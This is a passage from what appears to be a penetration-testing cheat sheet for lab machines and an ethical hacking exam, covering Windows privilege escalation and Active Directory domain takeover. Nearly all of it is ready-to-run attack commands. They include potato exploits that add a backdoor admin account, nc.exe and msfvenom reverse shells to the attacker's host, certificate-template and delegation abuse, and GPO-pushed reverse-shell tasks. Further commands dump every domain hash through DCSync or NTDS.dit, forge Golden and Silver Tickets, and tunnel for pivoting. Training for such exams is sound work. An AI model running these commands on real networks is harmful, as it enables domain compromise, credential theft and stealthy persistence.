.\GodPotato-NET4.exe -cmd "net user hacker Password123! /add && net localgroup administrators hacker /add"

# --- PRINTSPOOFER (Windows Server 2016 / 2019 / Windows 10) ---
#> Same SeImpersonate privesc abusing the print spooler: `-i -c cmd.exe` gives an interactive SYSTEM shell
#- -i : interactive mode (shell in the current console)
#- -c "<command>" : command to run as SYSTEM
.\PrintSpoofer64.exe -i -c cmd.exe
.\PrintSpoofer64.exe -c "C:\Temp\nc.exe $TUN0 $LPORT -e cmd.exe"

# --- JUICYPOTATO-NG (Modern, bypasses DCOM mitigations) ---
#> Updated variant that bypasses recent DCOM mitigations: try it if GodPotato/PrintSpoofer fail
#- -t * : tries both token-creation methods (CreateProcessAsUser and CreateProcessWithToken)
#- -p "<program>" : executable to launch as SYSTEM
#- -a "<args>" : arguments passed to the program
.\JuicyPotatoNG.exe -t * -p "C:\Windows\System32\cmd.exe" -a "/c C:\Temp\nc.exe $TUN0 $LPORT -e cmd.exe"
```

---

### Tier 3: Unquoted Service Paths & Service Permissions
```powershell
# 1. Look for unquoted service paths containing spaces:
#> A path with spaces and no quotes, in a service started as SYSTEM: plant an intermediate .exe and it runs on restart
#- wmic service get ... : lists name, path and start mode of every service
#- findstr /i "Auto" : keeps only auto-start services
#- findstr /i /v "C:\Windows\\" : excludes (/v) the system services under C:\Windows
wmic service get name,displayname,pathname,startmode | findstr /i "Auto" | findstr /i /v "C:\Windows\\"

# If the path is: C:\Program Files\My Service\service.exe
# You can plant: C:\Program.exe or C:\Program Files\My.exe

# 2. Check if a service binary is overwritable:
#> accesschk shows where the Users group has write permissions: a writable service binary = SYSTEM on restart
# Using Sysinternals' accesschk.exe:
#- /accepteula : accepts the licence automatically (avoids the first-run prompt)
#- -u : suppresses errors (cleaner output)
#- -v : verbose output with detailed permissions
#- -w : shows only objects with write permission
#- -c : treats the name as a Windows service (with * = all services)
#- "Users" : the account/group whose permissions to check
accesschk.exe /accepteula -uvwc "Users" *
accesschk.exe /accepteula -uwc "Users" "C:\Program Files\*"
```

---

### Tier 4: AlwaysInstallElevated (MSI Installers)
If both of these registry keys are set to `1`:
```powershell
#> If both keys equal 1, any MSI package is installed as SYSTEM: trivial privesc
#- reg query ...\Installer /v AlwaysInstallElevated : reads the policy value in HKCU and HKLM (both must equal 1)
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated

# 1. On Kali generate a malicious MSI payload:
#> Create an MSI installer that opens a reverse shell: it will run with the policy's elevated privileges
#- -p windows/x64/shell_reverse_tcp : 64-bit reverse TCP shell payload
#- LHOST / LPORT : IP and port your listener listens on
#- -f msi : MSI installer output format
#- -o privesc.msi : output file
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$TUN0 LPORT=$LPORT -f msi -o privesc.msi

# 2. On the target install the package (runs with SYSTEM privileges):
#> Install the MSI silently: thanks to the Windows policy it runs as SYSTEM and you get the privileged shell
#- /quiet : no user interaction during the install
#- /qn : no graphical interface (no UI)
#- /i : installs the given package
msiexec /quiet /qn /i C:\Temp\privesc.msi
```

---

### Tier 5: LAPS (Local Administrator Password Solution)
If the machine is domain-joined and protected by LAPS, the compromised user might have the right to read the local root password:
```bash
# From Kali with netexec:
#> If you have the right to read LAPS, netexec shows you that machine's local admin password
#- netexec ldap : uses the LDAP protocol against the target
#- -u / -p : user and password to authenticate
#- --laps : requests and extracts the readable LAPS passwords
netexec ldap $IP -u $USER -p $PASS --laps

# With pyLAPS:
#> Alternative to extract LAPS passwords via LDAP that you have read rights on
#- -d / -u / -p : domain, user and password
#- --dc-ip : IP of the Domain Controller to query
pyLAPS.py -d $DOMAIN -u $USER -p $PASS --dc-ip $DC_IP
```

---

### Tier 6: Automated Enumeration with winPEAS
```powershell
# Run winPEAS saving the colored output
#> Automated enumeration that highlights privesc vectors in red/yellow: start from those instead of guessing
#- quiet : does not print the banner (cleaner output)
#- cmd : uses colors/format compatible with cmd.exe
#- > C:\Temp\winpeas_out.txt : redirects output to a file to review at leisure
.\winPEASany.exe quiet cmd > C:\Temp\winpeas_out.txt

# --- WINPEAS VISUAL TRIAGE ---
# Look EXCLUSIVELY for evidence highlighted in:
# 🟥 RED/YELLOW: 99% an immediate PrivEsc vector (Token, in-memory credentials, AlwaysInstallElevated)
# 🟥 RED: anomalous item or a weakly-permissioned service
```

---

## 8. Active Directory Domain Escalation & Domain Dominance

Once you've obtained a domain user, the goal is to gain control of the whole Domain (`Domain Admin` / `Enterprise Admin` / `DC$`).

```
[1. BloodHound Ingestion (full domain graph map)]
  ↓
[2. ADCS Abuse (Certipy: ESC1, ESC4, ESC8 NTLM Relay)]
  ↓
[3. Resource-Based Constrained Delegation (RBCD Abuse)]
  ↓
[4. Shadow Credentials & PKINIT (pywhisker / Certipy)]
  ↓
[5. gMSA Exploitation (Group Managed Service Accounts)]
  ↓
[6. Group Policy Abuse (pyGPOAbuse / SharpGPOAbuse)]
  ↓
[7. DCSync & Local NTDS.dit Extraction -> Domain Compromise]
```

---

### 8.1 BloodHound Ingestion & Graph Analysis
```bash
# 1. Collect AD data from Kali without raising alarms
#> Collects the whole domain (users, groups, ACLs, sessions) into a zip: the map you plan the attack on
#- bloodhound-python : BloodHound collector in Python (from Linux, no binary on the target)
#- -u $USER -p $PASS : valid domain credentials
#- -d $DOMAIN : domain name
#- -dc dc.$DOMAIN : FQDN of the Domain Controller
#- -c All : collects every data category (collection method)
#- --zip : compresses the resulting JSON into a single zip to upload
#- -ns $IP : DNS name server to use (typically the DC's IP)
bloodhound-python -u $USER -p $PASS -d $DOMAIN -dc dc.$DOMAIN -c All --zip -ns $IP

# 2. Start Neo4j and BloodHound on your Kali machine:
#> Starts the database and the GUI where you load the zip and visually see paths to Domain Admin
sudo neo4j start
bloodhound &

# 3. Drag the generated zip into the BloodHound interface and look for:
#> The key queries: shortest path to Domain Admin, and who has control (GenericAll/WriteDacl) over which objects
# - "Find Shortest Paths to Domain Admins"
# - "Find Principals with GenericAll / WriteDacl / GenericWrite"
```

---

### 8.2 ADCS, Active Directory Certificate Services (`Certipy` / ESC1 & ESC8)

```bash
# 1. ADCS vulnerability enumeration (find vulnerable templates ESC1, ESC2, ESC3, ESC4, ESC8):
#> Scans certificate templates for misconfigurations (ESC1-ESC8): often the cleanest, most stable path to Domain Admin
#- certipy find : Certipy's ADCS enumeration module
#- -u $USER@$DOMAIN -p $PASS : credentials (user@domain format)
#- -dc-ip $DC_IP : IP of the Domain Controller
#- -vulnerable : show only templates with exploitable misconfigurations
#- -stdout : print the result to screen instead of saving to a file
certipy find -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP -vulnerable -stdout
```

#### 8.2.1 ESC1 Attack (Client Authentication + Enrollee Supplies SAN)
```bash
# 1. Request a certificate impersonating the Domain Administrator:
#> On an ESC1 template, request a certificate specifying someone else's UPN (administrator): the certificate will identify you as them
#- certipy req : requests issuance of a certificate
#- -u/-p : the low-privileged user's credentials
#- -ca <CA_NAME> : name of the issuing Certificate Authority
#- -target dc.$DOMAIN : CA/enrollment host
#- -template <VULN_TEMPLATE> : vulnerable template (ESC1)
#- -upn administrator@$DOMAIN : UPN to impersonate (the ESC1 template allows it)
certipy req -u $USER@$DOMAIN -p $PASS -ca <CA_NAME> -target dc.$DOMAIN -template <VULN_TEMPLATE> -upn administrator@$DOMAIN

# 2. Request a Kerberos TGT with the obtained certificate (.pfx) and recover the NTLM hash:
#> The certificate gives you the Administrator's TGT and NTLM hash via PKINIT: then log in Pass-the-Hash with evil-winrm
#- certipy auth : authenticates via PKINIT using a certificate
#- -pfx administrator.pfx : certificate+key obtained in step 1
#- -dc-ip $DC_IP : Domain Controller IP (returns the TGT and NTLM hash)
certipy auth -pfx administrator.pfx -dc-ip $DC_IP
# Get the Administrator's NTLM hash and connect with Evil-WinRM:
#> With the NTLM hash you just got, log in Pass-the-Hash as Administrator: Domain Admin reached
evil-winrm -i $DC_IP -u Administrator -H <NTLM_HASH>
```

#### 8.2.2 ESC8 Attack (Coerced Authentication + NTLM Relay to Web Enrollment)
If the CA exposes the HTTP `/certsrv/` interface without EPA (Extended Protection for Authentication):

```bash
# 1. On Kali, start the relay server toward the CA's Web Enrollment endpoint:
#> ESC8: you listen and relay incoming authentication to the CA web interface to get a certificate issued in the victim's name
#- impacket-ntlmrelayx : NTLM authentication relay
#- -t http://ca.../certfnsh.asp : relay target (the CA web-enrollment endpoint)
#- -smb2support : accept incoming SMB2/3 connections
#- --adcs : ADCS mode (requests a certificate through the relay)
#- --template DomainController : certificate template to request
impacket-ntlmrelayx -t http://ca.$DOMAIN/certsrv/certfnsh.asp -smb2support --adcs --template DomainController

# 2. Force the Domain Controller to authenticate to Kali (PetitPotam / SpoolSample):
#> Force the DC to connect to you (coercion): the relay will use its identity to get a certificate as DC$
#- CoerceAuthentication.py : coercion script (forces the DC to authenticate)
#- -u/-p/-d : credentials and domain
#- $TUN0 : your IP (where the DC will connect → ntlmrelayx)
#- $DC_IP : IP of the Domain Controller to coerce
python3 CoerceAuthentication.py -u $USER -p $PASS -d $DOMAIN $TUN0 $DC_IP

# 3. ntlmrelayx generates the Domain Controller's certificate in base64; authenticate:
#> With the DC's certificate you authenticate as DC$ and can DCSync the whole domain: game over
certipy auth -pfx dc_compromised.pfx -dc-ip $DC_IP
```

#### 8.2.3 ESC4 Attack (Vulnerable Certificate Template Access Control)
If you have write permissions (`GenericAll`/`WriteOwner`/`WriteDacl`) on a certificate template object:

```bash
# 1. Overwrite the template's configuration with one vulnerable to ESC1:
#> With write access on the template, reconfigure it to be exploitable as ESC1 (a backup is saved automatically)
#- certipy template : module that modifies a certificate template
#- -u/-p/-dc-ip : credentials and Domain Controller
#- -template <VULN_TEMPLATE> : the template you have write access to
#- -write-default-configuration : rewrites it with an insecure ESC1-like config (automatic JSON backup)
certipy template -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP -template <VULN_TEMPLATE> -write-default-configuration

# 2. Request a certificate impersonating the Domain Administrator (as in ESC1):
#> With the template now vulnerable, request a certificate specifying the administrator's UPN
certipy req -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP -target dc.$DOMAIN -ca <CA_NAME> -template <VULN_TEMPLATE> -upn administrator@$DOMAIN

# 3. Authenticate with the obtained certificate:
#> Same ending as ESC1: PKINIT gives you the Administrator's NTLM hash
certipy auth -pfx administrator.pfx -dc-ip $DC_IP

# 4. (Optional) Restore the template's original configuration to avoid leaving traces:
#> Put the template back using the JSON backup saved in step 1, to stay stealthy
#- -write-configuration <VULN_TEMPLATE>.json : reapplies the original config from the JSON backup
#- -no-save : doesn't create a new backup (you're restoring, not modifying)
certipy template -u $USER@$DOMAIN -p $PASS -dc-ip $DC_IP -template <VULN_TEMPLATE> -write-configuration <VULN_TEMPLATE>.json -no-save
```

---

### 8.3 Resource-Based Constrained Delegation (RBCD)
If BloodHound shows that your user has write permissions (`GenericAll`, `GenericWrite`, `WriteProperty`) on the Domain Controller's computer object or a target server:

```bash
# 1. Add a fake computer account you control to the domain:
#> Create your own computer account: it will be the identity "from" which you delegate to impersonate others on the target
#- impacket-addcomputer $DOMAIN/$USER:$PASS : creates a computer account (needs MachineAccountQuota>0)
#- -computer-name 'ATTACKER$' : name of the created computer (trailing $ marks a machine account)
#- -computer-pass 'CompPass123!' : password of the new computer account
#- -dc-ip $DC_IP : IP of the Domain Controller
impacket-addcomputer $DOMAIN/$USER:$PASS -computer-name 'ATTACKER$' -computer-pass 'CompPass123!' -dc-ip $DC_IP

# 2. Configure the msDS-AllowedToActOnBehalfOfOtherIdentity attribute on the target:
#> Having write access on the target computer object, authorize your computer to impersonate anyone toward it
#- impacket-rbcd : manages Resource-Based Constrained Delegation
#- -action write : sets (writes) the delegation on the target object
#- -delegate-to 'TARGET_DC$' : the target computer to impersonate toward
#- -delegate-from 'ATTACKER$' : your computer account (the delegating identity)
#- -dc-ip $DC_IP $DOMAIN/$USER:$PASS : DC and credentials with write rights
impacket-rbcd -action write -delegate-to 'TARGET_DC$' -delegate-from 'ATTACKER$' -dc-ip $DC_IP $DOMAIN/$USER:$PASS

# 3. Request a service TGS ticket impersonating the Domain Administrator:
#> Leveraging the delegation, request a service ticket (cifs) as Administrator against the target
#- impacket-getST : requests a Service Ticket via S4U (delegation)
#- -spn cifs/target_dc.$DOMAIN : target service (cifs = file/exec access)
#- -impersonate Administrator : the user to impersonate in the ticket
#- -dc-ip $DC_IP $DOMAIN/'ATTACKER$:CompPass123!' : DC and your computer account's credentials
impacket-getST -spn cifs/target_dc.$DOMAIN -impersonate Administrator -dc-ip $DC_IP $DOMAIN/'ATTACKER$:CompPass123!'

# 4. Export the TGS ticket into the current session and run commands as SYSTEM:
#> Load the ticket into KRB5CCNAME and run commands as Administrator on the target: full control
#- export KRB5CCNAME=...ccache : tells Kerberos which ticket to use
#- impacket-wmiexec -k -no-pass : execution via WMI using Kerberos (-k) with no password (-no-pass)
export KRB5CCNAME=Administrator@cifs_target_dc.ccache
impacket-wmiexec -k -no-pass target_dc.$DOMAIN
```

> [!example]- 💡 Real HTB Memo: Support (BloodHound GenericAll & RBCD Attack)
> On *Support*, BloodHound showed that user `armando`'s group held `GenericAll` permissions on the Domain Controller's `DC$` computer account. By creating a fake computer with `impacket-addcomputer` and setting up the delegation with `rbcd.py`, an impersonation TGS ticket for the Administrator was generated, achieving full control of the Domain Controller.

#### 8.3.1 "Classic" Constrained Delegation (non Resource-Based)
If BloodHound/`findDelegation.py` shows an account with `msDS-AllowedToDelegateTo` already set toward a specific SPN (no write access needed, it's a pre-existing delegation):

```bash
# 1. Enumerate accounts with constrained delegation already configured:
#> Look for accounts that can already impersonate anyone toward a specific SPN: no write permission required
#- impacket-findDelegation : lists accounts with delegation configured (constrained/unconstrained/RBCD)
#- $DOMAIN/$USER:$PASS -dc-ip $DC_IP : credentials and Domain Controller
impacket-findDelegation $DOMAIN/$USER:$PASS -dc-ip $DC_IP

# 2. Request a service ticket impersonating the Administrator toward that SPN:
#> With the credentials of the account holding the delegation, request a ticket as Administrator for the allowed service
#- -spn <ALLOWED_SPN> : the SPN the account is allowed to delegate toward
#- -impersonate Administrator : user to impersonate
#- '$DOMAIN/<ACCOUNT_WITH_DELEGATION>:<PASSWORD>' : credentials of the account holding the delegation
impacket-getST -spn <ALLOWED_SPN> -impersonate Administrator '$DOMAIN/<ACCOUNT_WITH_DELEGATION>:<PASSWORD>' -dc-ip $DC_IP

# 3. Load the ticket and run commands against the target service:
#> With the ticket in KRB5CCNAME, access the target service impersonating the Administrator
export KRB5CCNAME=Administrator@<ALLOWED_SPN>.ccache
impacket-wmiexec -k -no-pass <TARGET_FQDN>
```

---

### 8.4 Shadow Credentials & PKINIT (`pywhisker` / `Certipy`)
If you have `GenericAll` or `WriteKeyCredentialLink` permissions on a user or computer account:
```bash
# Inject Shadow Credentials and generate a PKINIT certificate:
#> With GenericAll/WriteKeyCredentialLink, write a key onto the target and authenticate via PKINIT without touching its password
#- certipy shadow auto : adds a Key Credential and authenticates in one automatic step
#- -u/-p : your credentials (with rights over the target)
#- -account TargetUser : the victim account to inject the shadow credential into
#- -dc-ip $DC_IP : IP of the Domain Controller
certipy shadow auto -u $USER@$DOMAIN -p $PASS -account TargetUser -dc-ip $DC_IP
```

---

### 8.5 gMSA Exploitation (Group Managed Service Accounts)
Group Managed Service Accounts (gMSA) have passwords managed by Active Directory. If the user is part of the group authorized in the `msDS-GroupMSAMembership` attribute:

```bash
# 1. Direct read of the gMSA's password and NTLM hash via LDAP:
#> gMSAs have AD-managed passwords: if you're in the group authorized to read them, netexec extracts them via LDAP
#- netexec ldap $IP : NetExec LDAP module
#- -u $USER -p $PASS : credentials (you must be in the msDS-GroupMSAMembership group)
#- --gmsa : reads and extracts Group Managed Service Account passwords
netexec ldap $IP -u $USER -p $PASS --gmsa

# 2. Or with the dedicated readgmsapassword script:
#> Alternative with a dedicated script to compute the gMSA's password/hash from the managed blob
#- readgmsapassword.py : computes the gMSA's password/hash from the managed blob
#- -u/-p/-d/-dc-ip : credentials, domain and Domain Controller
python3 readgmsapassword.py -u $USER -p $PASS -d $DOMAIN -dc-ip $DC_IP

# 3. Using the extracted NTLM hash to connect to authorized services:
#> Use the gMSA's NTLM hash to access via Pass-the-Hash the services it runs (often privileged)
evil-winrm -i $IP -u 'gmsa_account$' -H <GMSA_NTLM_HASH>
```

---

### 8.6 Group Policy Objects (GPO) Abuse
If BloodHound shows that the user has `GenericAll`, `GenericWrite` or `WriteProperty` permissions on a domain GPO object:

```bash
# 1. Inject an Immediate Scheduled Task on every domain machine with pyGPOAbuse:
#> With control over a GPO, inject a scheduled task that will run on every machine the GPO applies to
#- pyGPOAbuse.py : abuses a writable GPO by injecting a scheduled task
#- -gpo-id "{GUID}" : GUID of the GPO you have write access to
#- -powershell -powershell-command "..." : PowerShell payload to run (here a reverse shell)
#- -taskname "SecuritySync" : name of the scheduled task created
#- -user/-password/-domain/-dc-ip : credentials, domain and DC
python3 pyGPOAbuse.py -gpo-id "{GPO-GUID-IDENTIFIED}" -powershell -powershell-command "C:\Temp\nc.exe $TUN0 $LPORT -e cmd.exe" -taskname "SecuritySync" -user $USER -password $PASS -domain $DOMAIN -dc-ip $DC_IP

# 2. Alternative from a compromised Windows target with SharpGPOAbuse:
#> Same GPO abuse but from an already-compromised Windows shell (.NET version)
#- SharpGPOAbuse.exe : .NET version, run on a compromised Windows host
#- --AddComputerTask : adds a computer-level task (runs as SYSTEM)
#- --TaskName/--Author/--Command/--Arguments : name, author and command of the task
#- --GPOName "Default Domain Policy" : name of the target GPO
#- --force : applies without confirmation prompts
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "SyncTask" --Author $DOMAIN\$USER --Command "cmd.exe" --Arguments "/c C:\Temp\nc.exe $TUN0 $LPORT -e cmd.exe" --GPOName "Default Domain Policy" --force
```

---

### 8.7 DCSync Attack & Local NTDS.dit Extraction

#### 8.7.1 DCSync Network Attack (With AD Replication Rights)
If the user holds the `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All` permissions:

```bash
# 1. Dump every NTLM hash of every domain account (including krbtgt):
#> With replication rights (DCSync) ask the DC for every domain hash, including krbtgt: total compromise
#- impacket-secretsdump $DOMAIN/$USER:$PASS@$DC_IP : credential dump (credentials@DC)
#- -just-dc : performs a DCSync, extracts only the domain (NTDS) hashes via replication
impacket-secretsdump $DOMAIN/$USER:$PASS@$DC_IP -just-dc

# 2. Immediate connection to the Domain Controller as Domain Administrator:
#> With the Administrator's hash you just extracted, log straight into the DC with Pass-the-Hash
evil-winrm -i $DC_IP -u Administrator -H <ADMIN_HASH_FROM_SECRETSDUMP>
```

#### 8.7.2 Local Extraction of `NTDS.dit` on the Domain Controller
If you've obtained a privileged shell on a Domain Controller but the network dump is blocked:

```powershell
# 1. Immediate dump with ntdsutil (creates a folder with NTDS.dit and the SYSTEM registry):
#> Shell on the DC but network dump blocked: ntdsutil creates a consistent copy of NTDS.dit + the registry to exfiltrate
#- ntdsutil : native AD database management utility
#- "ac i ntds" : 'activate instance ntds', selects the AD database instance
#- "ifm" "create full C:\Temp\dump" : creates install media (a consistent copy of NTDS.dit + SYSTEM)
#- q q : exits ntdsutil's two prompt levels
ntdsutil "ac i ntds" "ifm" "create full C:\Temp\dump" q q

# 2. Or via Volume Shadow Copy (VSSAdmin):
#> NTDS.dit is in use and can't be copied directly: grab it from a shadow copy and also save the SYSTEM hive
#- vssadmin create shadow /for=C: : creates a shadow copy of volume C: (bypasses the file lock)
#- copy \\?\GLOBALROOT\...\NTDS.dit : copies NTDS.dit from the shadow copy
#- reg save hklm\system ... : saves the SYSTEM hive (holds the boot key to decrypt NTDS)
vssadmin create shadow /for=C:
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\Windows\NTDS\NTDS.dit C:\Temp\ntds.dit
reg save hklm\system C:\Temp\system.save

# 3. On Kali extract every hash from the dump:
#> Extract every domain hash offline from NTDS.dit + SYSTEM: like a DCSync but starting from the files
#- -ntds C:\Temp\ntds.dit : the AD database file to read from
#- -system C:\Temp\system.save : SYSTEM hive with the decryption key
#- LOCAL : offline mode (parses the files, not a network connection)
impacket-secretsdump -ntds C:\Temp\ntds.dit -system C:\Temp\system.save LOCAL
```

---

### 8.8 Unconstrained Delegation Abuse (Coercion + TGT Capture)
If BloodHound shows a computer with the `TRUSTED_FOR_DELEGATION` flag (e.g. an application server, often the DC itself):

```bash
# 1. On Kali, start krbrelayx in listener mode to capture incoming TGTs:
#> Stay listening: any machine with unconstrained delegation that authenticates to you hands over its full TGT
#- krbrelayx.py : Kerberos authentication relay/capture
#- -dc-ip $DC_IP : IP of the Domain Controller
#- -ip $TUN0 : local IP to listen on
#- -l /tmp/loot : folder to save the loot in
#- -f ccache : saves captured TGTs in ccache format
python3 krbrelayx.py -dc-ip $DC_IP -ip $TUN0 -l /tmp/loot -f ccache

# 2. Force the Domain Controller to authenticate to the host with unconstrained delegation (coercion):
#> Force the DC to connect to the unconstrained-delegation host: its TGT will be intercepted by krbrelayx
#- CoerceAuthentication.py : forces the DC to authenticate (coercion)
#- -u/-p/-d : credentials and domain
#- <UNCONSTRAINED_DELEGATION_HOST> : host the DC authenticates to (where krbrelayx listens)
#- $DC_IP : IP of the Domain Controller to coerce
python3 CoerceAuthentication.py -u $USER -p $PASS -d $DOMAIN <UNCONSTRAINED_DELEGATION_HOST> $DC_IP

# 3. Load the captured DC$ TGT and run DCSync:
#> With the Domain Controller's TGT in hand, ask the DC itself for every domain hash: total compromise
#- export KRB5CCNAME=.../<DC>.ccache : uses the captured DC TGT
#- impacket-secretsdump -k -no-pass ... -just-dc : DCSync via Kerberos (-k) with no password (-no-pass)
export KRB5CCNAME=/tmp/loot/<DC>.ccache
impacket-secretsdump -k -no-pass $DOMAIN/'DC$'@dc.$DOMAIN -just-dc
```

---

### 8.9 Golden & Silver Ticket Forging (Persistence with `ticketer.py`)
With the NTLM hash of `krbtgt` (from a DCSync, see 8.7) or a service account's hash, you can forge valid Kerberos tickets without touching the DC again:

```bash
# Golden Ticket: valid TGT for any user/service in the domain, signed with the krbtgt hash:
#> With the krbtgt hash, forge a TGT for any user (even a non-existent one): unlimited, persistent domain access
#- impacket-ticketer : forges Kerberos tickets offline
#- -nthash <KRBTGT_NTHASH> : krbtgt's NTLM hash (signs the Golden Ticket)
#- -domain-sid <DOMAIN_SID> : the domain SID (e.g. from lookupsid/secretsdump)
#- -domain $DOMAIN : domain FQDN
#- baduser : username to put in the ticket (may not exist)
impacket-ticketer -nthash <KRBTGT_NTHASH> -domain-sid <DOMAIN_SID> -domain $DOMAIN baduser

# Silver Ticket: TGS valid only for a specific service, signed with that service account's hash:
#> With the service account's NTLM hash, forge a ticket for just that service (e.g. cifs): stealthier, never touches the DC
#- -nthash <SERVICE_ACCOUNT_NTHASH> : the service account's hash (signs the Silver Ticket)
#- -spn cifs/target.$DOMAIN : the service's SPN (the presence of -spn triggers Silver mode)
impacket-ticketer -nthash <SERVICE_ACCOUNT_NTHASH> -domain-sid <DOMAIN_SID> -domain $DOMAIN -spn cifs/target.$DOMAIN baduser

# Load the forged ticket (saved as <user>.ccache) and run commands:
#> The forged ticket is used like any other: load it into KRB5CCNAME and authenticate via Kerberos
export KRB5CCNAME=baduser.ccache
impacket-wmiexec -k -no-pass target.$DOMAIN
```

> [!info] Golden vs Silver
> The Golden Ticket (signed with `krbtgt`) grants access to *any* service in the domain: it's the ultimate persistence but noisier. The Silver Ticket (signed with a single service account's hash) grants access only to that specific service, never touching the Domain Controller: stealthier, detectable only by monitoring that service account itself.

---

## 9. Pivoting & Port Forwarding (Windows)

### 9.1 Chisel Windows Client
```bash
# 1. On Kali: start the Chisel server listening:
#> Open the server side of the tunnel on your Kali box: the agent on the target will connect here (reverse)
#- chisel server : starts the server side of the tunnel
#- -p 8000 : port the server listens on
#- --reverse : lets clients request reverse port forwards/socks (required for outbound pivoting)
chisel server -p 8000 --reverse

# 2. On the Windows target (reverse port forward a local port, e.g. 3389 or 8080):
#> Forward one of the target's internal ports (e.g. RDP 3389) all the way to your Kali box, through the firewall
#- chisel.exe client $TUN0:8000 : connects to the Chisel server on your Kali box
#- R:3389:127.0.0.1:3389 : reverse forward — port 3389 on Kali forwards to the target's local 3389
.\chisel.exe client $TUN0:8000 R:3389:127.0.0.1:3389

# 3. Full SOCKS5 proxy toward the internal subnet:
#> Sets up a SOCKS5 proxy: with proxychains you reach the whole internal subnet behind the target
#- R:socks : opens a reverse SOCKS5 proxy on Kali (default port 1080) that exits through the target's network
.\chisel.exe client $TUN0:8000 R:socks
```

### 9.2 Ligolo-ng Windows Agent
```powershell
# On the Windows target: connect the agent to Kali
#> The agent opens a tunnel to Ligolo: on the Kali side you create a tun interface and browse the internal network like a VPN
#- -connect $TUN0:11601 : connects to the Ligolo proxy listening on your Kali box (default port 11601)
#- -ignore-cert : skips verification of the proxy's self-signed TLS certificate
.\ligolo-agent.exe -connect $TUN0:11601 -ignore-cert
```

### 9.3 Netsh Portproxy (Built-in Windows Port Redirection)
```powershell
# Redirect traffic from port 8080 on the Windows machine to port 80 on Kali:
#> Windows' built-in port redirection: useful for pivoting without loading external tools the AV would block
#- portproxy add v4tov4 : creates an IPv4→IPv4 redirection rule
#- listenport=8080 listenaddress=0.0.0.0 : port and address the target listens on
#- connectport=80 connectaddress=$TUN0 : destination port and address to forward to
#- portproxy show all : lists all active redirection rules
netsh interface portproxy add v4tov4 listenport=8080 listenaddress=0.0.0.0 connectport=80 connectaddress=$TUN0
netsh interface portproxy show all
```

### 9.4 SSH Port Forwarding (if the target has an SSH server)
```bash
# --- Local Port Forwarding (remote port brought to local Kali) ---
#> Requires OpenSSH Server running on the target (an optional Windows feature, common on modern Servers) or WSL: brings one of its internal ports to you with no chisel
#- -L 8080:127.0.0.1:8080 : local (Kali) port 8080 forwards to 8080 as seen from the target
#- -N : runs no remote command (tunnel only)
#- -f : sends ssh to the background after authentication
ssh -L 8080:127.0.0.1:8080 $USER@$IP -N -f

# --- Dynamic SOCKS Proxy (full SOCKS tunnel over SSH) ---
#> A single SSH tunnel becomes a SOCKS proxy into the whole network reachable from the target: zero extra tools on the target
#- -D 1080 : opens a dynamic SOCKS proxy on local port 1080
#- -N -f : no remote command, in the background
ssh -D 1080 $USER@$IP -N -f                             # Use it with proxychains!

# --- Remote Port Forwarding (Kali port exposed on the Target) ---
#> Expose one of your services (e.g. a listener) on the target: useful when the target has to reach you
#- -R 4444:127.0.0.1:4444 : port 4444 on the remote side forwards to local (Kali) 4444
#- -N -f : no remote command, in the background
ssh -R 4444:127.0.0.1:4444 attacker@$TUN0 -N -f
```

---

## 10. Flags, Persistence & Reporting

```powershell
# 1. Retrieve User and Root flags
#> The flags: user.txt on the user's Desktop, root.txt on the Administrator's, the machine's goal
type C:\Users\*\Desktop\user.txt
type C:\Users\Administrator\Desktop\root.txt

# 2. Verify flag integrity with SHA256
#> SHA256 hash of the flags as report evidence that you genuinely obtained them
Get-FileHash -Algorithm SHA256 C:\Users\*\Desktop\user.txt
Get-FileHash -Algorithm SHA256 C:\Users\Administrator\Desktop\root.txt

# 3. Snapshot of identity and domain
#> Final evidence for the writeup: who you are, on which host, and in which domain at the moment of compromise
whoami /all
hostname
ipconfig /all
```

---

## 11. ACL Abuse & Exam Path (BloodHound → bloodyAD → Kerberoast → SeBackup)

The Active Directory attack chain typical of the Ethical Hacking exam and of many HTB machines: credential-less SMB enumeration, share looting, BloodHound graph, ACL abuse with `bloodyAD`, targeted Kerberoasting, access with `evil-winrm`, and privilege escalation via `SeBackupPrivilege`.

### 11.1 SMB Null-Session Enumeration & Share Looting
First vector when there are no credentials and no website (the exam's initial flow):
```bash
# 1. Try guest, anonymous and a null session (the null session often works)
#> First move with no credentials: guest or a null session is often enough to list shares and get started
netexec smb $IP -u 'Guest' -p ''
netexec smb $IP -u '' -p ''
netexec smb $IP -u '' -p '' --shares

# 2. User enumeration via RID brute (even with null/guest)
#> Get the domain's user list even without a login, by brute-forcing RIDs: material for spraying and roasting
#- --rid-brute : enumerates users by iterating RIDs (works even with a null session)
#- --users : lists the domain users (here via the guest account)
netexec smb $IP -u '' -p '' --rid-brute
netexec smb $IP -u 'guest' -p '' --users

# 3. UDP scan if TCP vectors are exhausted
#> When TCP offers no vector, UDP ports (SNMP, etc.) can open new paths (an exam step)
sudo nmap -sU --top-ports 100 -Pn -oN scans/udp.nmap $IP

# 4. Access and recursively download readable shares
#> Bulk-download readable shares and search files for credentials (e.g. the exam's db.conf with svc-db)
smbclient //$IP/Shares -N -c 'recurse ON; prompt OFF; mget *'

# 5. With credentials found in files (e.g. db.conf), re-enumerate shares
#> Having found credentials, re-enumerate shares: you might now see folders previously denied (READ/WRITE)
netexec smb $IP -u '$USER' -p '$PASS' --shares
```

### 11.2 BloodHound Ingestion from Linux (rusthound-ce / bloodhound-python)
Generate the domain graph from the attacker machine and load it into BloodHound CE:
```bash
# 1. rusthound-ce, fast collection in Rust (exam method)
#> Fast AD graph collection (exam method): produces the zip to load into BloodHound to find the attack path
#- rusthound-ce : BloodHound CE collector written in Rust (very fast)
#- -i $IP : IP of the Domain Controller
#- -u '$USER' -p '$PASS' : domain credentials
#- -d $DOMAIN : domain name
#- -z : compresses the output into a zip ready for BloodHound
rusthound-ce -i $IP -u '$USER' -p '$PASS' -d $DOMAIN -z

# 2. bloodhound-python, alternative that collects every collection method
#> Python alternative that collects every method: use it if rusthound-ce isn't available
#- -u/-p/-d : credentials and domain
#- -ns $IP : DNS name server (the DC's IP)
#- -c all : every collection method
#- --zip : compresses the JSON into a single zip
